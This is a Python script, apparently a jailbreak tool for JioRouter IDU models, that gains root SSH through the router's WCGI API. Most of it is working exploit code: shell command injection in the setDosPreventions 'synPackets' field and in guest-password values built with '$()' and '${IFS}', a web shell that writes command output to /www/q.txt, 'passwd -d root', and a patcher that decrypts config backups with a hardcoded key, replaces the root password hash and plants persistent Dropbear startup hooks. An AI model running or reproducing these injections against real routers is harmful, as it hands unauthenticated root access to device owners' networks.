#!/usr/bin/env python3
"""Smart Multi-Route JioRouter (6J11 / 6J01 / 6101) Root SSH Unlocker & Web Shell.

Supports:
  1. Interactive Web Shell / -c '<cmd>' / -ssh (classic maxshell_daddy.py behavior)
  2. -auto mode: Version-aware, zero-risk multi-route SSH unlock:
       - Route 1: WCGI setDosPreventions injection (with clean settings restore)
       - Route 2: WCGI changeUserPassword guest-account injection
       - Route 3: Pure-Python Breeze encrypted config backup patcher (for <= R2.0.19.0,
                  no OpenSSL/WSL/UART required)
"""

import ctypes
import glob
import gzip
import hashlib
import io
import json
import os
import re
import secrets
import socket
import string
import sys
import tarfile
import time
import webbrowser

import requests
import readline  # noqa: F401
from cryptography.hazmat.primitives import padding as sym_pad
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

urllib3 = __import__("urllib3")
urllib3.disable_warnings()

# Enable ANSI Virtual Terminal colors on Windows 10/11 consoles
if os.name == "nt":
    try:
        _k32 = ctypes.windll.kernel32
        for _std in (-11, -12):
            _h = _k32.GetStdHandle(_std)
            _mode = ctypes.c_uint32()
            if _k32.GetConsoleMode(_h, ctypes.byref(_mode)):
                _k32.SetConsoleMode(_h, _mode.value | 0x0007)
    except Exception:
        pass

C_RST = "\033[0m"
C_BOLD = "\033[1m"
C_CYAN = "\033[96m"
C_GREEN = "\033[92m"
C_YELLOW = "\033[93m"
C_RED = "\033[91m"
C_MAGENTA = "\033[95m"
C_WHITE = "\033[97m"


def info(msg):
    print(f"{C_CYAN}[*]{C_RST} {msg}", flush=True)


def ok_msg(msg):
    print(f"{C_GREEN}[+]{C_RST} {msg}", flush=True)


def warn_msg(msg):
    print(f"{C_YELLOW}[!]{C_RST} {msg}", flush=True)


def err_msg(msg):
    print(f"{C_RED}[-]{C_RST} {msg}", flush=True)


STOCK_BACKUP_KEY = "/etc/server.key"
BREEZE_OUT_NAME = "breeze_restore_WITH_SSH.tar.gz"
DEFAULT_SSH_PASS = "Admin@2002"
DROPBEAR_START = 'ps w 2>/dev/null | grep -q "[d]ropbear -" || dropbear -p 0.0.0.0:22'
IDU_SSH_INIT = (
    "#!/bin/sh /etc/rc.common\n"
    "START=99\n"
    "STOP=01\n"
    "start() { dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1 || dropbear -p 0.0.0.0:22 >/dev/null 2>&1; return 0; }\n"
    "stop()  { killall dropbear >/dev/null 2>&1; return 0; }\n"
    "reload() { start; }\n"
)

ITOA64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"

HELP = f"""{C_CYAN}{C_BOLD}
========================================================================
   MaxShell Daddy - Smart JioRouter (6J11 / 6J01 / 6101) SSH Unlocker
========================================================================{C_RST}
  [*] Works on JioRouter IDU 6J11, 6J01 (6401 etc.), and 6101
  [*] Supports Route 1 (DoS API), Route 2 (Guest Password API),
      and Route 3 (Pure-Python Breeze Offline Config Backup Patcher)

Usage:
  python -B maxshell_daddy.py admin:"Admin@2002"@192.168.31.1
  python -B maxshell_daddy.py admin:"Admin@2002"@192.168.31.1 -ssh
  python -B maxshell_daddy.py admin:"Admin@2002"@192.168.31.1 -auto

Options:
  -c '<cmd>'     Execute single command via WCGI and exit
  -ssh           Enable Dropbear SSH on port 22 via WCGI DoS vector
  -auto          Smart multi-route SSH unlock (version check + fallback)
  --series TAG   Optional label (6J11 / 6J01 / 6101) for display
  -h             Show this help
"""


def _to64(val, count):
    return "".join(ITOA64[(val >> (6 * idx)) & 0x3F] for idx in range(count))


def md5_crypt(password, salt):
    """Pure-Python OpenSSL-compatible MD5-crypt ($1$salt$hash) for /etc/shadow."""
    salt = salt[:8]
    pw_b = password.encode("utf-8")
    salt_b = salt.encode("utf-8")
    alt = hashlib.md5(pw_b + salt_b + pw_b).digest()
    ctx = hashlib.md5(pw_b + b"$1$" + salt_b)
    ln = len(pw_b)
    while ln > 0:
        ctx.update(alt[: min(16, ln)])
        ln -= 16
    i = len(pw_b)
    while i:
        ctx.update(b"\x00" if (i & 1) else pw_b[:1])
        i >>= 1
    final = ctx.digest()
    for r in range(1000):
        c = hashlib.md5()
        c.update(pw_b if (r & 1) else final)
        if r % 3:
            c.update(salt_b)
        if r % 7:
            c.update(pw_b)
        c.update(final if (r & 1) else pw_b)
        final = c.digest()
    p = (
        _to64((final[0] << 16) | (final[6] << 8) | final[12], 4)
        + _to64((final[1] << 16) | (final[7] << 8) | final[13], 4)
        + _to64((final[2] << 16) | (final[8] << 8) | final[14], 4)
        + _to64((final[3] << 16) | (final[9] << 8) | final[15], 4)
        + _to64((final[4] << 16) | (final[10] << 8) | final[5], 4)
        + _to64(final[11], 2)
    )
    return f"$1${salt}${p}"


def openssl_pbkdf2_decrypt(blob, passphrase=STOCK_BACKUP_KEY):
    """Decrypt OpenSSL 'enc -pbkdf2 -aes256' blob without calling openssl.exe."""
    if len(blob) < 32 or blob[:8] != b"Salted__":
        raise ValueError("Invalid backup file (missing OpenSSL Salted__ header).")
    salt, ct = blob[8:16], blob[16:]
    if not ct or (len(ct) % 16) != 0:
        raise ValueError("Encrypted backup payload size is corrupted.")
    dk = hashlib.pbkdf2_hmac("sha256", passphrase.encode("utf-8"), salt, 10000, 48)
    dec = Cipher(algorithms.AES(dk[:32]), modes.CBC(dk[32:48])).decryptor()
    padded = dec.update(ct) + dec.finalize()
    unp = sym_pad.PKCS7(128).unpadder()
    return unp.update(padded) + unp.finalize()


def openssl_pbkdf2_encrypt(plain, passphrase=STOCK_BACKUP_KEY):
    """Encrypt bytes into OpenSSL 'enc -pbkdf2 -aes256' compatible blob."""
    salt = os.urandom(8)
    dk = hashlib.pbkdf2_hmac("sha256", passphrase.encode("utf-8"), salt, 10000, 48)
    padder = sym_pad.PKCS7(128).padder()
    padded = padder.update(plain) + padder.finalize()
    enc = Cipher(algorithms.AES(dk[:32]), modes.CBC(dk[32:48])).encryptor()
    return b"Salted__" + salt + enc.update(padded) + enc.finalize()


def _norm_tar_key(name):
    return name.lstrip("./").rstrip("/")


def _set_root_hash_text(shadow_text, pw_hash):
    lines = shadow_text.splitlines(True)
    replaced = False
    for idx, line in enumerate(lines):
        if line.startswith("root:"):
            fields = line.rstrip("\r\n").split(":")
            if len(fields) < 2:
                raise ValueError("Malformed root entry in etc/shadow.")
            fields[1] = pw_hash
            lines[idx] = ":".join(fields) + "\n"
            replaced = True
            break
    if not replaced:
        raise ValueError("Backup etc/shadow has no root: user entry.")
    return "".join(lines)


def _insert_before_exit_text(existing, line):
    lines = existing.splitlines()
    if line in lines:
        return existing if existing.endswith("\n") else existing + "\n"
    for idx in range(len(lines) - 1, -1, -1):
        if lines[idx].strip() == "exit 0":
            lines.insert(idx, line)
            break
    else:
        lines.append(line)
    return "\n".join(lines) + "\n"


def _append_line_text(existing, line):
    lines = existing.splitlines()
    if line in lines:
        return existing if existing.endswith("\n") else existing + "\n"
    if existing and not existing.endswith("\n"):
        existing += "\n"
    return existing + line + "\n"


def _make_reg_tarinfo(name, data_bytes, mode=0o644):
    ti = tarfile.TarInfo(name=name)
    ti.size = len(data_bytes)
    ti.mode = mode
    ti.mtime = int(time.time())
    ti.uid = 0
    ti.gid = 0
    ti.uname = "root"
    ti.gname = "root"
    return ti


def _make_sym_tarinfo(name, linkname):
    ti = tarfile.TarInfo(name=name)
    ti.type = tarfile.SYMTYPE
    ti.linkname = linkname
    ti.mode = 0o777
    ti.mtime = int(time.time())
    ti.uid = 0
    ti.gid = 0
    ti.uname = "root"
    ti.gname = "root"
    return ti


def breeze_patch_backup(src_path, out_path, root_password=DEFAULT_SSH_PASS):
    """Decrypt stock Jio config backup, inject Dropbear SSH cleanly in-memory, and re-encrypt."""
    if not os.path.isfile(src_path):
        raise FileNotFoundError(f"Backup file not found: {src_path}")
    if os.path.abspath(src_path) == os.path.abspath(out_path):
        raise ValueError("Output path would overwrite original backup file.")

    raw_enc = open(src_path, "rb").read()
    tar_gz_bytes = openssl_pbkdf2_decrypt(raw_enc, STOCK_BACKUP_KEY)

    entries = []
    prefix = ""
    shadow_idx = None
    firewall_cfg_text = ""

    with tarfile.open(fileobj=io.BytesIO(tar_gz_bytes), mode="r:gz") as tf:
        for member in tf.getmembers():
            bname = os.path.basename(member.name)
            if bname.startswith("._") or bname == ".DS_Store":
                continue
            norm = member.name.replace("\\", "/")
            stripped = _norm_tar_key(norm)
            if stripped.startswith("..") or os.path.isabs(stripped):
                raise ValueError(f"Unsafe path in archive: {member.name}")
            if member.isreg():
                payload = tf.extractfile(member).read()
            else:
                payload = None
            entries.append((member, payload))
            if stripped == "etc/shadow" or stripped.endswith("/etc/shadow"):
                shadow_idx = len(entries) - 1
                if norm.startswith("./"):
                    prefix = "./"
            if stripped == "etc/config/firewall" or stripped.endswith("/etc/config/firewall"):
                if payload:
                    firewall_cfg_text = payload.decode("utf-8", "replace")

    if shadow_idx is None or entries[shadow_idx][1] is None:
        raise ValueError("Decrypted archive has no etc/shadow; not a valid Jio config backup.")

    # Use prefix style matching original archive (usually './etc/...' or 'etc/...')
    if not prefix and entries and entries[0][0].name.startswith("./"):
        prefix = "./"

    salt = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(8))
    pw_hash = md5_crypt(root_password, salt)

    # Rebuild archive cleanly in memory with uid=0, gid=0, uname=root, gname=root
    seen_targets = set()
    patched_entries = []

    def want_name(rel):
        return f"{prefix}{rel}"

    target_rel_shadow = _norm_tar_key(entries[shadow_idx][0].name)
    fw_includes_user = "firewall.user" in firewall_cfg_text

    extra_hooks = {
        "etc/rc.local": (_insert_before_exit_text, 0o755),
        "etc/mwan3.user": (_append_line_text, 0o755),
    }
    if fw_includes_user:
        extra_hooks["etc/firewall.user"] = (_append_line_text, 0o755)

    for idx, (member, payload) in enumerate(entries):
        # Shallow copy TarInfo safely
        ti = tarfile.TarInfo(name=member.name)
        ti.type = member.type
        ti.mode = member.mode
        ti.mtime = member.mtime
        ti.linkname = member.linkname
        ti.uid = 0
        ti.gid = 0
        ti.uname = "root"
        ti.gname = "root"
        ti.devmajor = member.devmajor
        ti.devminor = member.devminor

        rel = _norm_tar_key(member.name)
        seen_targets.add(rel)

        if idx == shadow_idx:
            new_text = _set_root_hash_text(payload.decode("utf-8", "surrogateescape"), pw_hash)
            new_bytes = new_text.encode("utf-8", "surrogateescape")
            ti.size = len(new_bytes)
            ti.mode = 0o600
            patched_entries.append((ti, new_bytes))
            continue

        matched_hook = next((h for h in extra_hooks if rel == h or rel.endswith("/" + h)), None)
        if matched_hook and not member.issym():
            fn, hmode = extra_hooks[matched_hook]
            cur_text = (payload or b"").decode("utf-8", "surrogateescape")
            new_bytes = fn(cur_text, DROPBEAR_START).encode("utf-8", "surrogateescape")
            ti.type = tarfile.REGTYPE
            ti.size = len(new_bytes)
            ti.mode = hmode
            patched_entries.append((ti, new_bytes))
            continue

        if rel in ("etc/init.d/idu-ssh", "etc/rc.d/S99idu-ssh", "etc/rc.d/K01idu-ssh"):
            # Replaced freshly below
            continue

        ti.size = len(payload) if payload is not None else 0
        patched_entries.append((ti, payload))

    # Add missing hook files
    for rel, (fn, hmode) in extra_hooks.items():
        if not any(s == rel or s.endswith("/" + rel) for s in seen_targets):
            data_b = fn("", DROPBEAR_START).encode("utf-8")
            patched_entries.append((_make_reg_tarinfo(want_name(rel), data_b, hmode), data_b))

    # Add persistent /etc/init.d/idu-ssh & rc.d symlinks (no Windows symlink needed!)
    init_b = IDU_SSH_INIT.encode("utf-8")
    patched_entries.append((_make_reg_tarinfo(want_name("etc/init.d/idu-ssh"), init_b, 0o755), init_b))
    patched_entries.append((_make_sym_tarinfo(want_name("etc/rc.d/S99idu-ssh"), "../init.d/idu-ssh"), None))
    patched_entries.append((_make_sym_tarinfo(want_name("etc/rc.d/K01idu-ssh"), "../init.d/idu-ssh"), None))

    out_buf = io.BytesIO()
    with tarfile.open(fileobj=out_buf, mode="w:gz") as out_tf:
        for ti, payload in patched_entries:
            if ti.isreg():
                out_tf.addfile(ti, io.BytesIO(payload or b""))
            else:
                out_tf.addfile(ti)

    mod_tar_gz = out_buf.getvalue()
    enc_blob = openssl_pbkdf2_encrypt(mod_tar_gz, STOCK_BACKUP_KEY)

    with open(out_path, "wb") as f:
        f.write(enc_blob)

    # Roundtrip verification before returning
    chk_tar = openssl_pbkdf2_decrypt(open(out_path, "rb").read(), STOCK_BACKUP_KEY)
    with tarfile.open(fileobj=io.BytesIO(chk_tar), mode="r:gz") as vtf:
        vmembers = vtf.getmembers()
        vnames = [_norm_tar_key(m.name) for m in vmembers]
        if not any(n.endswith("etc/shadow") for n in vnames):
            raise RuntimeError("Self-check failed: rebuilt backup missing etc/shadow.")
        if any(m.uid != 0 or m.gid != 0 for m in vmembers):
            raise RuntimeError("Self-check failed: archive ownership is not root:root.")
        rc_m = next((m for m in vmembers if _norm_tar_key(m.name).endswith("etc/rc.local")), None)
        rc_body = vtf.extractfile(rc_m).read().decode("utf-8", "replace") if rc_m else ""
        if DROPBEAR_START not in rc_body:
            raise RuntimeError("Self-check failed: Dropbear hook missing in etc/rc.local.")

    return out_path


def _tcp_open(host, port, timeout=1.5):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


def _wait_ssh_port(host, seconds=8):
    deadline = time.time() + seconds
    while time.time() < deadline:
        if _tcp_open(host, 22, timeout=1.5):
            return True
        time.sleep(1.0)
    return False


def _parse_release(ver_str):
    m = re.search(r"_R(\d+(?:\.\d+)+)", ver_str or "")
    if not m:
        return None
    return tuple(int(p) for p in m.group(1).split("."))


def _rand_salt3():
    return (
        secrets.choice(string.ascii_uppercase)
        + secrets.choice(string.ascii_lowercase)
        + secrets.choice(string.digits)
    )


def _find_recent_backup_candidates(search_dirs):
    candidates = []
    now = time.time()
    skip_tokens = ("factory.ubi", "sysupgrade.bin", "initramfs", "breeze_restore", "plink", "maxshell")
    for d in search_dirs:
        if not d or not os.path.isdir(d):
            continue
        for pat in ("*.tar.gz", "*.tgz", "*.bin", "*.cfg", "*backup*", "*config*"):
            for fp in glob.glob(os.path.join(d, pat)):
                if not os.path.isfile(fp):
                    continue
                low = os.path.basename(fp).lower()
                if any(t in low for t in skip_tokens):
                    continue
                try:
                    sz = os.path.getsize(fp)
                    mt = os.path.getmtime(fp)
                    if 1024 <= sz <= 5 * 1024 * 1024 and (now - mt) <= 3600:
                        with open(fp, "rb") as hdr_f:
                            if hdr_f.read(8) == b"Salted__":
                                candidates.append((mt, fp))
                except Exception:
                    pass
    candidates.sort(reverse=True)
    return [p for _, p in candidates]


class WcgiClient:
    def __init__(self, host):
        self.host = host
        self.url = f"https://{host}/WCGI"
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers["Content-Type"] = "application/json"
        self.device_model = ""

    def api_req(self, method, params=None, timeout=10):
        d = {"jsonrpc": "2.0", "method": method}
        if params is not None:
            d["params"] = params
        try:
            return self.s.post(self.url, json=d, timeout=timeout)
        except Exception:
            return None

    def api(self, method, params=None, timeout=10):
        r = self.api_req(method, params, timeout=timeout)
        if r is None:
            return {}
        try:
            return r.json()
        except Exception:
            return {}

    def login(self, user, pw):
        self.s.cookies.clear()
        self.s.headers.pop("Authorization", None)
        self.api_req("preLogin")
        resp = self.api_req("login", {"username": user, "password": pw})
        if resp is None:
            return False, "Connection failed (HTTPS 192.168.31.1 unreachable)"
        try:
            r = resp.json()
        except Exception:
            return False, "Invalid JSON response from /WCGI"

        code = r.get("code")
        results = r.get("results") or {}
        if code == "ERR_LOGIN_DUPLICATE_ADMIN" and results.get("token") and results.get("loggedId"):
            warn_msg("Another Web UI admin session was open; taking over session cleanly...")
            tok = results["token"].split("-", 1)[0]
            self.s.headers["Authorization"] = f"Bearer {tok}"
            self.api("postLogin", {"loggedId": results["loggedId"], "authHeader": f"Bearer {tok}"})
            flags = results.get("deviceFlags") or {}
            self.device_model = str(flags.get("DEVICE_MODEL") or "")
            return True, ""

        if r.get("forcedLogin") or r.get("status") == "OK":
            t = results.get("token", "")
            if "-" in t:
                t, sess = t.split("-", 1)
                self.s.cookies.set("sysauth", sess, domain=self.host, path="/")
            else:
                self.s.cookies.set("sysauth", resp.cookies.get("sysauth", ""), domain=self.host, path="/")
            self.s.headers["Authorization"] = f"Bearer {t}"
            flags = results.get("deviceFlags") or {}
            self.device_model = str(flags.get("DEVICE_MODEL") or "")
            li = results.get("loggedId", "")
            pl = {"authHeader": f"Bearer {t}"}
            if li:
                pl["loggedId"] = li
            self.api("postLogin", pl)
            return True, ""
        return False, r.get("message") or code or "Login failed"

    def logout(self):
        if "Authorization" in self.s.headers:
            self.api_req("logout", timeout=5)
            self.s.headers.pop("Authorization", None)
            self.s.cookies.clear()

    def ensure_session(self, user, pw):
        ok, msg = self.login(user, pw)
        if not ok:
            return False, msg, pw
        st = self.api("getSessionStatus").get("status")
        if st != "OK":
            warn_msg("Fresh factory router detected (Setup wizard incomplete). Completing setup with Admin@2002...")
            self.api(
                "setFactoryReset",
                {
                    "adminPassword": DEFAULT_SSH_PASS,
                    "confirmAdminPassword": DEFAULT_SSH_PASS,
                    "guestPassword": "Guest@07",
                    "confirmGuestPassword": "Guest@07",
                },
            )
            time.sleep(1.5)
            ok2, msg2 = self.login("admin", DEFAULT_SSH_PASS)
            if not ok2:
                return False, msg2, pw
            ok_msg(f"Initial router setup completed (admin / {DEFAULT_SSH_PASS}).")
            return True, "", DEFAULT_SSH_PASS
        return True, "", pw

    def run_dos_cmd(self, cmd):
        tag = f"MAX{int(time.time() * 1000000) % 999999}X"
        payload = f"128;echo '{tag}' > /www/q.txt 2>&1;({cmd}) >> /www/q.txt 2>&1;"
        self.api_req(
            "setDosPreventions",
            {"synPacketStatus": True, "synPackets": payload},
            timeout=15,
        )
        try:
            time.sleep(0.5)
            out = requests.get(f"https://{self.host}/q.txt", verify=False, timeout=5).text.strip()
            if out and tag in out:
                return out.replace(tag + "\n", "").replace(tag, "").strip()
        except Exception:
            pass
        return ""


def _breeze_interactive_flow(host, admin_pass, series_label=""):
    print(f"\n{C_YELLOW}{C_BOLD}" + "=" * 72)
    print("  [ROUTE 3] BREEZE OFFLINE CONFIG BACKUP UNLOCK (NO UART REQUIRED!)")
    print("=" * 72 + f"{C_RST}")
    print(f"{C_WHITE}  This firmware build did not respond to Route 1 (DoS API) or Route 2 (Guest API).")
    print("  On older builds (<= R2.0.19.0) or backup-enabled UIs, NO soldering or")
    print(f"  UART is needed! Follow these 2 clear steps in your browser:{C_RST}")
    print()
    print(f"{C_CYAN}{C_BOLD}  --- STEP 1 OF 2: Download Config Backup from Router ---{C_RST}")
    print(f"    1. Opening in browser : {C_YELLOW}https://{host}{C_RST}")
    print(f"       Login              : Username = {C_GREEN}admin{C_RST}  |  Password = {C_GREEN}{admin_pass}{C_RST}")
    print(f"    2. Go to Menu         : {C_CYAN}Administration -> Management -> Backup Settings{C_RST}")
    print(f"    3. Save the backup file into your {C_YELLOW}Downloads{C_RST} folder (or this folder).")
    print(f"    {C_MAGENTA}(Note: If your Web UI has NO Backup/Restore option, type Q to abort -> UART needed){C_RST}")
    print()

    try:
        webbrowser.open(f"https://{host}")
    except Exception:
        pass

    search_dirs = [
        os.getcwd(),
        os.path.join(os.path.expanduser("~"), "Downloads"),
        os.path.join(os.path.expanduser("~"), "Desktop"),
    ]

    src_backup = None
    while True:
        try:
            cands = _find_recent_backup_candidates(search_dirs)
            if cands:
                latest = cands[0]
                print(f"{C_GREEN}  [Auto-Detected Backup]:{C_RST} {C_WHITE}{latest}{C_RST}")
                ans = input(f"  {C_CYAN}[?]{C_RST} Press {C_GREEN}ENTER{C_RST} to patch this file (or paste full path / Q to abort): ").strip().strip('"')
                if ans.lower() == "q":
                    return False
                src_backup = ans if ans else latest
            else:
                ans = input(f"  {C_CYAN}[?]{C_RST} Drag-and-drop / paste Backup file path here (or ENTER to re-scan, Q to abort): ").strip().strip('"')
                if ans.lower() == "q":
                    return False
                if not ans:
                    continue
                src_backup = ans
        except (EOFError, KeyboardInterrupt):
            return False

        if not os.path.isfile(src_backup):
            err_msg(f"File not found: {src_backup}")
            continue

        out_path = os.path.abspath(BREEZE_OUT_NAME)
        info(f"Decrypting & patching {os.path.basename(src_backup)} in memory...")
        try:
            breeze_patch_backup(src_backup, out_path, DEFAULT_SSH_PASS)
            break
        except Exception as exc:
            err_msg(f"Could not patch backup: {exc}")
            warn_msg("Please select the stock configuration backup downloaded from Administration -> Management -> Backup Settings.")

    print(f"\n{C_GREEN}{C_BOLD}" + "=" * 72)
    print(f"  [OK] MODIFIED BACKUP READY! NO DATA WAS RISKIED.")
    print("=" * 72 + f"{C_RST}")
    print(f"  {C_WHITE}Exact File To Restore:{C_RST}")
    print(f"    {C_YELLOW}{C_BOLD}{out_path}{C_RST}")
    print()
    print(f"{C_CYAN}{C_BOLD}  --- STEP 2 OF 2: Upload Modified File to Enable SSH ---{C_RST}")
    print(f"    1. In Router Web UI ({C_YELLOW}https://{host}{C_RST}):")
    print(f"       Go to: {C_CYAN}Administration -> Management -> Restore Settings{C_RST}")
    print(f"    2. Select ONLY this file:")
    print(f"       {C_YELLOW}{BREEZE_OUT_NAME}{C_RST}  (inside folder: {os.path.dirname(out_path)})")
    print(f"    3. Click {C_GREEN}Restore / Upload{C_RST} and confirm router reboot.")
    print(f"    4. Wait ~10 sec after router begins rebooting, then press {C_GREEN}ENTER{C_RST} below!")
    print(f"{C_GREEN}{C_BOLD}" + "=" * 72 + f"{C_RST}\n")

    try:
        ans2 = input(f"  {C_CYAN}[?]{C_RST} Press {C_GREEN}ENTER{C_RST} after uploading '{BREEZE_OUT_NAME}' (or Q to abort): ").strip()
    except (EOFError, KeyboardInterrupt):
        return False
    if ans2.lower() == "q":
        return False

    info("Waiting up to 120 seconds for router reboot & Dropbear SSH (port 22)...")
    if _wait_ssh_port(host, seconds=120):
        ok_msg(f"Root SSH port 22 is LIVE on {host} after Breeze restore!")
        return True

    err_msg("Port 22 did not open after 120 seconds.")
    warn_msg(f"Tip: On some older builds, log into Web UI (https://{host}/#/WAN/DualWan), enable Dual WAN temporarily, then re-run.")
    return False


def smart_auto_unlock(host, user, pw, series_label=""):
    print(f"\n{C_CYAN}{C_BOLD}" + "-" * 72)
    print(f"  Smart Multi-Route SSH Unlocker ({series_label or 'JioRouter AX6000'})")
    print("-" * 72 + f"{C_RST}")

    client = WcgiClient(host)
    info(f"Logging into https://{host}/WCGI as '{user}'...")
    ok, msg, active_pw = client.ensure_session(user, pw)
    if not ok:
        err_msg(f"WCGI login failed: {msg}")
        return 1

    # Step 1: Read-only probe of firmware version & model
    fw_res = client.api("getFirmwareDetails").get("results") or {}
    fw_ver = str(fw_res.get("firmwareVersion") or fw_res.get("softwareVersion") or "").strip()
    hw_model = (client.device_model or "").strip().upper()
    rel = _parse_release(fw_ver)

    ok_msg(f"Connected! Model: {C_YELLOW}{hw_model or 'Unknown'}{C_RST} | Stock Firmware: {C_YELLOW}{fw_ver or 'Unknown'}{C_RST}")

    # Early read-only model mismatch guard BEFORE attempting any unlock exploit
    allowed_map = {
        "6J11": {"JIDU6J11", "JIDU6111", "JIDU6411", "JIDU6611", "JIDU6711", "JIDU6811", "JIDU6911"},
        "6J01": {"JIDU6J01", "JIDU6201", "JIDU6401", "JIDU6601", "JIDU6701"},
        "6101": {"JIDU6101"},
    }
    if series_label in allowed_map and hw_model and hw_model.startswith("JIDU"):
        if hw_model not in allowed_map[series_label]:
            err_msg(f"WRONG FLASHER! Connected router is '{hw_model}', but you opened the '{series_label}' flasher!")
            warn_msg("Nothing was modified on router. Please run the matching flasher folder for your model.")
            client.logout()
            return 2

    if rel is not None:
        if rel <= (2, 0, 19, 0):
            warn_msg("Detected older build (<= R2.0.19.0): will probe API routes first, then Breeze Config Backup route.")
        elif rel >= (3, 2, 3) and series_label in ("6J01", "6101"):
            warn_msg("Detected newer MTK build (>= R3.2.3): testing API routes; if patched, Breeze/UART may be needed.")
        else:
            ok_msg("Firmware release is in the API-unlockable range - attempting automated network unlock!")

    # Step 2: Save existing DoS prevention state so we don't leave firewall settings altered
    orig_dos = None
    dos_get = client.api("getDosPreventions")
    if isinstance(dos_get, dict) and isinstance(dos_get.get("results"), dict):
        orig_dos = dos_get["results"]

    # Step 3: Route 1 - setDosPreventions injection
    info("Trying Route 1/3: WCGI DoS Prevention injection...")
    client.run_dos_cmd("passwd -d root")
    client.run_dos_cmd("killall dropbear")
    client.run_dos_cmd("dropbear -B")
    if orig_dos is not None:
        try:
            raw_st = orig_dos.get("synPacketStatus", False)
            orig_st = raw_st if isinstance(raw_st, bool) else str(raw_st).strip().lower() in ("1", "true", "on", "yes")
            restore_payload = {
                "synPacketStatus": orig_st,
                "synPackets": str(orig_dos.get("synPackets", "128")),
            }
            client.api_req("setDosPreventions", restore_payload, timeout=5)
        except Exception:
            pass

    if _wait_ssh_port(host, seconds=6):
        ok_msg(f"Route 1 SUCCEEDED! Root SSH (port 22) unlocked cleanly on {host}.")
        client.logout()
        return 0

    # Step 4: Route 2 - changeUserPassword Guest Account injection (no HTTP server needed!)
    warn_msg("Route 1 did not open port 22. Trying Route 2/3: Guest Password injection...")
    try:
        users_res = client.api("getUsers").get("results") or {}
        if isinstance(users_res, dict):
            user_list = users_res.get("results") or users_res.get("users") or []
        elif isinstance(users_res, list):
            user_list = users_res
        else:
            user_list = []
        guest = next((u for u in user_list if str(u.get("userType", "")) == "2"), None)
        if guest and guest.get("recordId"):
            rec_id = guest["recordId"]
            for cmd in ("passwd -d root", "killall dropbear", "dropbear -B", "dropbear -R", "dropbear -p 22"):
                encoded = f"{_rand_salt3()}$({cmd.replace(' ', '${IFS}')})"
                if len(encoded) > 32:
                    continue
                client.api(
                    "changeUserPassword",
                    {
                        "recordId": rec_id,
                        "password": encoded,
                        "changePassword": "1",
                        "userType": "2",
                    },
                )
                time.sleep(0.8)
            if _wait_ssh_port(host, seconds=7):
                ok_msg(f"Route 2 SUCCEEDED! Root SSH (port 22) unlocked cleanly on {host}.")
                client.logout()
                return 0
        else:
            warn_msg("No guest user (userType=2) found for Route 2.")
    except Exception as exc:
        warn_msg(f"Route 2 skipped ({exc}).")

    # Free admin Web UI session before opening browser for Route 3 (Breeze)
    client.logout()

    # Step 5: Route 3 - Pure-Python Breeze Config Backup Patcher (no UART needed if Backup/Restore exists)
    if _breeze_interactive_flow(host, active_pw, series_label=series_label):
        return 0

    err_msg("All automated/LAN software unlock routes did not open port 22.")
    warn_msg("If stock firmware is R3.2.3+ (patched, no Backup/Restore UI), use 3.3V USB-to-TTL UART + TFTP.")
    return 1


def main():
    if "-h" in sys.argv or "--help" in sys.argv or len(sys.argv) < 2:
        print(HELP)
        return 0

    args = {}
    i = 1
    while i < len(sys.argv):
        arg = sys.argv[i]
        if arg in ("-h", "--help"):
            print(HELP)
            return 0
        elif arg == "-c" and i + 1 < len(sys.argv):
            args["cmd"] = sys.argv[i + 1]
            i += 1
        elif arg == "--series" and i + 1 < len(sys.argv):
            args["series"] = sys.argv[i + 1]
            i += 1
        elif arg == "-ssh":
            args["ssh"] = True
        elif arg == "-auto":
            args["auto"] = True
        elif ":" in arg and "@" in arg:
            u, rest = arg.split(":", 1)
            p, h = rest.rsplit("@", 1)
            args["u"], args["p"], args["h"] = u, p, h
        i += 1

    if not all(k in args for k in ("u", "p", "h")):
        err_msg("Usage: maxshell_daddy.py username:password@ip [-auto | -ssh | -c '<cmd>']")
        return 1

    if args.get("auto"):
        return smart_auto_unlock(args["h"], args["u"], args["p"], args.get("series", ""))

    # Classic modes (-c and -ssh)
    client = WcgiClient(args["h"])
    ok, msg, _ = client.ensure_session(args["u"], args["p"])
    if not ok:
        err_msg(msg)
        return 1

    if args.get("cmd"):
        c = args["cmd"]
        if c.strip() == "ls" or c.strip().startswith("ls "):
            if "-C" not in c and "-l" not in c:
                c = c.replace("ls", "ls -C", 1)
            if "--color" not in c:
                c = c.replace("ls", "ls --color=always", 1)
        print(client.run_dos_cmd(c))
        return 0

    if args.get("ssh"):
        info("Starting Dropbear SSH server via Route 1...")
        client.run_dos_cmd("passwd -d root")
        client.run_dos_cmd("killall dropbear")
        client.run_dos_cmd("dropbear -B")
        if _wait_ssh_port(args["h"], seconds=8):
            ok_msg(f"SSH without password enabled on {args['h']}:22")
            return 0
        err_msg("SSH port 22 did not open.")
        return 1

    print(HELP)
    return 0


if __name__ == "__main__":
    sys.exit(main())
